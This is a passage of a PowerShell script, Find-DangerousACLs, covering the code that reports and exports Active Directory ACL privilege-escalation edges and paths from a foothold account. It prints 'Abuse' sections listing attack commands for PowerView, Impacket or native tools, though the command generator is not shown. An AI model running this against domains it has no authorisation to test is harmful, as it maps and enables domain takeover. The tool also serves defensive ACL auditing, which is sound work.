            if ($Node.Name -match '^S-1-') { $label = ('{0} (foreign principal)' -f $Node.Name) }
            elseif ($DomainNetbios) { $label = ('{0}\{1}' -f $DomainNetbios, $Node.Name) }
            else { $label = [string]$Node.Name }
        }
    }
    if ($WithClass -and $isPrincipal) { $label = ('{0} ({1})' -f $label, $Node.Class) }
    return $label
}

function Format-FdaSidLabel {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Sid,
        [Parameter(Mandatory = $true)]$Result,
        [switch]$WithClass
    )
    if ($Result.SidIndex.ContainsKey($Sid)) {
        return (Format-FdaNodeLabel -Node $Result.SidIndex[$Sid] -DomainNetbios $Result.DomainNetbios -WithClass:$WithClass)
    }
    return (Format-FdaSidName -Sid $Sid -SidIndex $Result.SidIndex -DomainNetbios $Result.DomainNetbios -DomainSid $Result.DomainSid)
}

function Get-FdaAbuseItems {
    <#
    .SYNOPSIS
        The distinct edges (direct and on paths) that get abuse commands printed.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)]$Result)
    $items = New-Object System.Collections.Generic.List[object]
    $seen = @{}
    $candidates = New-Object System.Collections.Generic.List[object]
    foreach ($edge in $Result.Edges) {
        $candidates.Add([pscustomobject]@{ Edge = $edge.Edge; TargetSid = $edge.TargetSid; TrusteeSid = $edge.TrusteeSid; TargetDn = $edge.TargetDn; TargetClass = $edge.TargetClass; Label = ('{0} on {1}' -f $edge.Edge, $edge.Target) })
    }
    foreach ($path in $Result.Paths) {
        foreach ($hop in $path.Hops) {
            $candidates.Add([pscustomobject]@{ Edge = $hop.Edge; TargetSid = $hop.TargetSid; TrusteeSid = $hop.ActorSid; TargetDn = $hop.TargetDn; TargetClass = $hop.TargetClass; Label = ('{0} on {1} (path step)' -f $hop.Edge, $hop.Target) })
        }
    }
    foreach ($candidate in $candidates) {
        $key = ('{0}|{1}|{2}' -f $candidate.Edge, $candidate.TargetSid, $candidate.TrusteeSid)
        if ($seen.ContainsKey($key)) { continue }
        $seen[$key] = $true
        $items.Add($candidate)
    }
    return $items.ToArray()
}

function Format-FdaReport {
    <#
    .SYNOPSIS
        Builds the report as coloured lines and prints nothing. Also fills the display names.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Result,
        [ValidateSet('Native', 'PowerView', 'Impacket', 'All')][string]$Toolkit = 'Native',
        [switch]$ShowAll
    )
    $lines = New-Object System.Collections.Generic.List[object]
    $rank = @{ Critical = 0; High = 1; Medium = 2; Low = 3 }
    $severityColor = @{ Critical = 'Red'; High = 'Yellow'; Medium = 'Cyan'; Low = 'Gray' }
    $add = {
        param([string]$Text, [string]$Color = 'Gray')
        $lines.Add([pscustomobject]@{ Text = $Text; Color = $Color })
    }
    $title = {
        param([string]$Text)
        $lines.Add([pscustomobject]@{ Text = ''; Color = 'Gray' })
        $lines.Add([pscustomobject]@{ Text = ('== {0} ==' -f $Text); Color = 'Cyan' })
    }

    # Display names.
    foreach ($edge in $Result.Edges) {
        $edge.Trustee = Format-FdaSidLabel -Sid $edge.TrusteeSid -Result $Result
        $edge.Target = Format-FdaSidLabel -Sid $edge.TargetSid -Result $Result -WithClass
    }
    foreach ($path in $Result.Paths) {
        $path.Goal = Format-FdaSidLabel -Sid $path.GoalSid -Result $Result -WithClass
        foreach ($hop in $path.Hops) {
            $hop.Principal = Format-FdaSidLabel -Sid $hop.PrincipalSid -Result $Result
            $hop.Actor = $hop.Principal
            if ($hop.ActorSid) { $hop.Actor = Format-FdaSidLabel -Sid $hop.ActorSid -Result $Result }
            $hop.Target = Format-FdaSidLabel -Sid $hop.TargetSid -Result $Result -WithClass
        }
    }
    if ($ShowAll) {
        foreach ($record in $Result.Other) {
            $record.Trustee = Format-FdaSidLabel -Sid $record.TrusteeSid -Result $Result
            $record.Target = Format-FdaSidLabel -Sid $record.TargetSid -Result $Result
            $record.Rights = Get-FdaRightName -Mask $record.Mask
            $typeName = ''
            if ($record.ObjectType -ne [guid]::Empty) { $typeName = Get-FdaGuidName -Schema $Result.Schema -Guid $record.ObjectType }
            if ($typeName) { $record.ObjectTypeName = $typeName } else { $record.ObjectTypeName = '' }
        }
    }

    # Header.
    $seconds = [Math]::Round(($Result.DurationMs / 1000.0), 1)
    & $add ('Find-DangerousACLs v{0}' -f $Result.Version) 'White'
    & $add ('Mode      : {0}' -f $Result.Mode) 'Gray'
    & $add ('Domain    : {0} ({1})' -f $Result.Domain, $Result.DomainDn) 'Gray'
    & $add ('Server    : {0} over {1}' -f $Result.Server, $Result.Transport) 'Gray'
    if ($null -ne $Result.Foothold) {
        & $add ('Foothold  : {0}\{1} ({2}), holding {3} SIDs' -f $Result.DomainNetbios, $Result.Foothold.Name, $Result.Foothold.Sid, $Result.Foothold.Sids.Count) 'Gray'
    }
    else {
        & $add ('Targets   : {0}' -f ($Result.Targets -join ', ')) 'Gray'
    }
    & $add ('Scope     : {0} objects in {1} page(s) under {2}, {3} s' -f $Result.ObjectsScanned, $Result.Pages, $Result.SearchBase, $seconds) 'Gray'
    if ($null -ne $Result.MachineAccountQuota) {
        & $add ('Quota     : ms-DS-MachineAccountQuota is {0}' -f $Result.MachineAccountQuota) 'Gray'
    }
    if ($Result.Mode -eq 'Outbound') {
        $goalLabels = New-Object System.Collections.Generic.List[string]
        foreach ($goalSid in $Result.Goals) { $goalLabels.Add((Format-FdaSidLabel -Sid $goalSid -Result $Result)) }
        & $add ('Goals     : {0}' -f ($goalLabels -join ', ')) 'Gray'
    }

    # Edges.
    $sortedEdges = @($Result.Edges | Sort-Object -Property @{ Expression = { $rank[$_.Severity] } }, @{ Expression = { $_.Target } })
    $sectionName = 'Direct escalation edges'
    if ($Result.Mode -eq 'Inbound') { $sectionName = 'Escalation edges on the targets' }
    & $title ('{0} ({1})' -f $sectionName, $sortedEdges.Count)
    if ($sortedEdges.Count -eq 0) {
        & $add 'None found. Use -ShowAll to see the ACEs that were recorded without an escalation edge.' 'DarkGreen'
    }
    else {
        & $add ('{0} {1} {2} {3} {4} {5}' -f (Format-FdaCell -Text 'Severity' -Width 9), (Format-FdaCell -Text 'Edge' -Width 22), (Format-FdaCell -Text 'Trustee' -Width 30), (Format-FdaCell -Text 'Target' -Width 44), (Format-FdaCell -Text 'Inh' -Width 4), 'Notes') 'White'
        foreach ($edge in $sortedEdges) {
            $inherit = 'no'
            if ($edge.IsInherited) { $inherit = 'yes' }
            $color = $severityColor[$edge.Severity]
            & $add ('{0} {1} {2} {3} {4} {5}' -f (Format-FdaCell -Text $edge.Severity -Width 9), (Format-FdaCell -Text $edge.Edge -Width 22), (Format-FdaCell -Text $edge.Trustee -Width 30), (Format-FdaCell -Text $edge.Target -Width 44), (Format-FdaCell -Text $inherit -Width 4), $edge.Notes) $color
        }
    }

    # Paths.
    if ($Result.Mode -eq 'Outbound') {
        & $title ('Paths ({0})' -f $Result.Paths.Count)
        if ($Result.Paths.Count -eq 0) {
            & $add 'No path from the foothold to a goal within -MaxDepth.' 'DarkGreen'
        }
        $number = 0
        foreach ($path in $Result.Paths) {
            $number++
            if ($path.Hops.Count -eq 0) {
                & $add ('[{0}] {1}: already held by the foothold' -f $number, $path.Goal) 'Yellow'
                continue
            }
            & $add ('[{0}] {1}  ({2} hop(s))' -f $number, $path.Goal, $path.Hops.Count) 'White'
            $hopNumber = 0
            foreach ($hop in $path.Hops) {
                $hopNumber++
                $inheritedTag = ''
                if ($hop.IsInherited) { $inheritedTag = ' [inherited]' }
                $holder = $hop.Principal
                if ($hop.ActorSid -and $hop.ActorSid -ne $hop.PrincipalSid) { $holder = ('{0} (as {1})' -f $hop.Principal, $hop.Actor) }
                & $add ('    {0}. {1} --{2}--> {3}{4}' -f $hopNumber, $holder, $hop.Edge, $hop.Target, $inheritedTag) $severityColor[$hop.Severity]
            }
        }
    }

    # Abuse.
    $abuseItems = @(Get-FdaAbuseItems -Result $Result)
    if ($abuseItems.Count -gt 0) {
        & $title ('Abuse ({0})' -f $Toolkit)
        $number = 0
        foreach ($item in $abuseItems) {
            $number++
            & $add ('[{0}] {1}' -f $number, $item.Label) 'White'
            $context = New-FdaAbuseContext -TargetSid $item.TargetSid -TrusteeSid $item.TrusteeSid -TargetDn $item.TargetDn -TargetClass $item.TargetClass -Result $Result -Server $Result.Server -Domain $Result.Domain -DomainNetbios $Result.DomainNetbios
            foreach ($command in @(Get-FdaAbuseCommand -Edge $item.Edge -TargetClass $item.TargetClass -Toolkit $Toolkit -Context $context)) {
                & $add ('    ' + $command) 'Gray'
            }
        }
    }

    # Summary.
    & $title 'Summary'
    & $add ('Critical {0}   High {1}   Medium {2}   Low {3}   |   Paths: {4}   |   Deny ACEs skipped: {5}' -f $Result.Summary.Critical, $Result.Summary.High, $Result.Summary.Medium, $Result.Summary.Low, $Result.Summary.PathsFound, $Result.DenyAcesSkipped) 'White'
    if ($Result.Other.Count -gt 0 -and -not $ShowAll) {
        & $add ('{0} ACE(s) without an escalation edge were recorded. -ShowAll prints them.' -f $Result.Other.Count) 'DarkGray'
    }

    # Other ACEs.
    if ($ShowAll) {
        & $title ('Other ACEs ({0})' -f $Result.Other.Count)
        if ($Result.Other.Count -gt 0) {
            & $add ('{0} {1} {2} {3} {4}' -f (Format-FdaCell -Text 'Trustee' -Width 30), (Format-FdaCell -Text 'Rights' -Width 44), (Format-FdaCell -Text 'Attribute or right' -Width 24), (Format-FdaCell -Text 'Inh' -Width 4), 'On') 'White'
            foreach ($record in @($Result.Other | Sort-Object -Property Trustee, Target, Rights)) {
                $inherit = 'no'
                if ($record.IsInherited) { $inherit = 'yes' }
                & $add ('{0} {1} {2} {3} {4}' -f (Format-FdaCell -Text $record.Trustee -Width 30), (Format-FdaCell -Text $record.Rights -Width 44), (Format-FdaCell -Text $record.ObjectTypeName -Width 24), (Format-FdaCell -Text $inherit -Width 4), $record.Target) 'Gray'
            }
        }
    }

    return [pscustomobject]@{ Lines = $lines.ToArray() }
}

function Write-FdaReport {
    <#
    .SYNOPSIS
        Prints a report. Colour is dropped with -NoColor or when output is redirected.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Report,
        [switch]$NoColor
    )
    $plain = [bool]$NoColor
    try {
        if ([Console]::IsOutputRedirected) { $plain = $true }
    }
    catch { }
    foreach ($line in $Report.Lines) {
        if ($plain -or -not $line.Color) { Write-Host $line.Text }
        else { Write-Host $line.Text -ForegroundColor $line.Color }
    }
}

function Export-FdaResult {
    <#
    .SYNOPSIS
        Exports by extension: .json, .csv or .md. Any other extension throws.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Result,
        [Parameter(Mandatory = $true)][string]$Path
    )
    $fullPath = [System.IO.Path]::GetFullPath($Path)
    $extension = [System.IO.Path]::GetExtension($fullPath).ToLowerInvariant()
    $utf8 = [System.Text.UTF8Encoding]::new($false)
    $rank = @{ Critical = 0; High = 1; Medium = 2; Low = 3 }
    $sortedEdges = @($Result.Edges | Sort-Object -Property @{ Expression = { $rank[$_.Severity] } }, @{ Expression = { $_.Target } })

    if ($extension -eq '.json') {
        $export = [ordered]@{}
        foreach ($property in $Result.PSObject.Properties) {
            if ($property.Name -ne 'SidIndex' -and $property.Name -ne 'Schema') { $export[$property.Name] = $property.Value }
        }
        [System.IO.File]::WriteAllText($fullPath, ($export | ConvertTo-Json -Depth 8), $utf8)
        return
    }

    if ($extension -eq '.csv') {
        $rows = @($sortedEdges | ForEach-Object {
            [pscustomobject]@{
                Account     = $_.Trustee
                RiskLevel   = $_.Severity
                Permissions = $_.Edge
                Impact      = $_.Notes
                TargetGroup = $_.Target
                TrusteeSid  = $_.TrusteeSid
                TargetSid   = $_.TargetSid
                TargetClass = $_.TargetClass
                TargetDn    = $_.TargetDn
                Sensitivity = $_.Sensitivity
                IsInherited = $_.IsInherited
            }
        })
        if ($rows.Count -gt 0) {
            $rows | Export-Csv -LiteralPath $fullPath -NoTypeInformation -Encoding UTF8
        }
        else {
            [System.IO.File]::WriteAllText($fullPath, "Account,RiskLevel,Permissions,Impact,TargetGroup`r`n", $utf8)
        }
        return
    }

    if ($extension -eq '.md') {
        $md = New-Object System.Collections.Generic.List[string]
        $md.Add(('# Find-DangerousACLs v{0}' -f $Result.Version))
        $md.Add('')
        $md.Add(('- Mode: {0}' -f $Result.Mode))
        $md.Add(('- Domain: {0} ({1})' -f $Result.Domain, $Result.DomainDn))
        $md.Add(('- Server: {0} over {1}' -f $Result.Server, $Result.Transport))
        if ($null -ne $Result.Foothold) {
            $md.Add(('- Foothold: {0} ({1}), {2} SIDs' -f $Result.Foothold.Name, $Result.Foothold.Sid, $Result.Foothold.Sids.Count))
        }
        else {
            $md.Add(('- Targets: {0}' -f ($Result.Targets -join ', ')))
        }
        $md.Add(('- Scope: {0} objects in {1} page(s), {2} ms' -f $Result.ObjectsScanned, $Result.Pages, $Result.DurationMs))
        $md.Add('')
        $sectionName = 'Direct escalation edges'
        if ($Result.Mode -eq 'Inbound') { $sectionName = 'Escalation edges on the targets' }
        $md.Add(('## {0} ({1})' -f $sectionName, $sortedEdges.Count))
        $md.Add('')
        $md.Add('| Severity | Edge | Trustee | Target | Inherited | Notes |')
        $md.Add('|---|---|---|---|---|---|')
        foreach ($edge in $sortedEdges) {
            $inherit = 'no'
            if ($edge.IsInherited) { $inherit = 'yes' }
            $md.Add(('| {0} | {1} | {2} | {3} | {4} | {5} |' -f $edge.Severity, $edge.Edge, ([string]$edge.Trustee).Replace('|', '\|'), ([string]$edge.Target).Replace('|', '\|'), $inherit, $edge.Notes))
        }
        if ($Result.Mode -eq 'Outbound') {
            $md.Add('')
            $md.Add(('## Paths ({0})' -f $Result.Paths.Count))
            $number = 0
            foreach ($path in $Result.Paths) {
                $number++
                if ($path.Hops.Count -eq 0) {
                    $md.Add('')
                    $md.Add(('{0}. **{1}**: already held by the foothold' -f $number, $path.Goal))
                    continue
                }
                $md.Add('')
                $md.Add(('{0}. **{1}** ({2} hops)' -f $number, $path.Goal, $path.Hops.Count))
                $md.Add('')
                $md.Add('```')
                $hopNumber = 0
                foreach ($hop in $path.Hops) {
                    $hopNumber++
                    $holder = $hop.Principal
                    if ($hop.ActorSid -and $hop.ActorSid -ne $hop.PrincipalSid) { $holder = ('{0} (as {1})' -f $hop.Principal, $hop.Actor) }
                    $md.Add(('{0}. {1} --{2}--> {3}' -f $hopNumber, $holder, $hop.Edge, $hop.Target))
                }
                $md.Add('```')
            }
        }
        $abuseItems = @(Get-FdaAbuseItems -Result $Result)
        if ($abuseItems.Count -gt 0) {
            $md.Add('')
            $md.Add('## Abuse (all toolkits)')
            $number = 0
            foreach ($item in $abuseItems) {
                $number++
                $md.Add('')
                $md.Add(('### {0}. {1}' -f $number, $item.Label))
                $md.Add('')
                $md.Add('```')
                $context = New-FdaAbuseContext -TargetSid $item.TargetSid -TrusteeSid $item.TrusteeSid -TargetDn $item.TargetDn -TargetClass $item.TargetClass -Result $Result -Server $Result.Server -Domain $Result.Domain -DomainNetbios $Result.DomainNetbios
                foreach ($command in @(Get-FdaAbuseCommand -Edge $item.Edge -TargetClass $item.TargetClass -Toolkit All -Context $context)) {
                    $md.Add($command)
                }
                $md.Add('```')
            }
        }
        $md.Add('')
        $md.Add('## Summary')
        $md.Add('')
        $md.Add(('- Critical: {0}' -f $Result.Summary.Critical))
        $md.Add(('- High: {0}' -f $Result.Summary.High))
        $md.Add(('- Medium: {0}' -f $Result.Summary.Medium))
        $md.Add(('- Low: {0}' -f $Result.Summary.Low))
        $md.Add(('- Paths: {0}' -f $Result.Summary.PathsFound))
        $md.Add(('- Deny ACEs skipped: {0}' -f $Result.DenyAcesSkipped))
        $md.Add('')
        [System.IO.File]::WriteAllText($fullPath, (($md.ToArray()) -join "`r`n"), $utf8)
        return
    }

    throw ('Unsupported export format ''{0}''. Use .json, .csv or .md.' -f $extension)
}

# =====================================================================
# Region 12: main helpers
# =====================================================================

function ConvertTo-FdaOptions {
    <#
    .SYNOPSIS
        Decides the mode from the bound parameters and collects legacy-flag notices.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][hashtable]$BoundParameters)

    $mode = 'Outbound'
    if ($BoundParameters.ContainsKey('ListEdges') -and $BoundParameters['ListEdges']) { $mode = 'Catalog' }
    elseif ($BoundParameters.ContainsKey('Targets') -and $BoundParameters['Targets']) { $mode = 'Inbound' }

    $outFile = $null
    if ($BoundParameters.ContainsKey('OutFile') -and $BoundParameters['OutFile']) { $outFile = [string]$BoundParameters['OutFile'] }
    elseif ($BoundParameters.ContainsKey('ExportCsv') -and $BoundParameters['ExportCsv']) { $outFile = [string]$BoundParameters['ExportCsv'] }

    $notices = New-Object System.Collections.Generic.List[string]
    $legacy = @(
        @{ Name = 'UseNativeMethods';        Note = 'everything is native now' },
        @{ Name = 'ExcludeExpectedAccounts'; Note = 'edge rules replaced the account filter, and nothing real is ever dropped' },
        @{ Name = 'Obfuscate';               Note = 'this version has no obfuscation or logging-evasion features' }
    )
    foreach ($item in $legacy) {
        if ($BoundParameters.ContainsKey($item.Name) -and $BoundParameters[$item.Name]) {
            $notices.Add(('-{0} is accepted for compatibility and ignored: {1}.' -f $item.Name, $item.Note))
        }
    }
    return [pscustomobject]@{ Mode = $mode; OutFile = $outFile; LegacyNotices = $notices.ToArray() }
}

function Resolve-FdaServer {
    <#
    .SYNOPSIS
        -Server, else the logon DC, else the domain locator; otherwise it throws.
    #>
    [CmdletBinding()]
    param(
        [string]$Server,
        [string]$Domain
    )
    if ($Server) { return $Server.Trim() }

    $domainDns = $Domain
    if (-not $domainDns -and $env:USERDNSDOMAIN) { $domainDns = $env:USERDNSDOMAIN }

    $logonServer = $env:LOGONSERVER
    if ($logonServer) {
        $name = $logonServer.TrimStart('\')
        if ($name -and $name -ne '*') {
            if ($name -notmatch '\.' -and $domainDns) { return ('{0}.{1}' -f $name, $domainDns) }
            return $name
        }
    }

    if ($domainDns) {
        try {
            $null = Add-Type -AssemblyName System.DirectoryServices.ActiveDirectory -ErrorAction Stop
            $context = [System.DirectoryServices.ActiveDirectory.DirectoryContext]::new('Domain', $domainDns)
            $domainObject = [System.DirectoryServices.ActiveDirectory.Domain]::GetDomain($context)
            foreach ($controller in $domainObject.DomainControllers) { return $controller.Name }
        }
        catch { }
    }
    throw 'Could not locate a domain controller. Pass -Server <dc.domain> (with -Domain and -Credential on a host that is not domain-joined).'
}

# =====================================================================
# Entry guard: dot-sourcing and IEX only define the functions; -File runs the tool.
# =====================================================================
if ($MyInvocation.MyCommand.Path -and $MyInvocation.InvocationName -ne '.') {
    try {
        $null = Find-DangerousACLs @PSBoundParameters
        exit 0
    }
    catch {
        Write-Error -Message ('Find-DangerousACLs failed: {0}' -f $_.Exception.Message) -ErrorAction Continue
        exit 1
    }
}

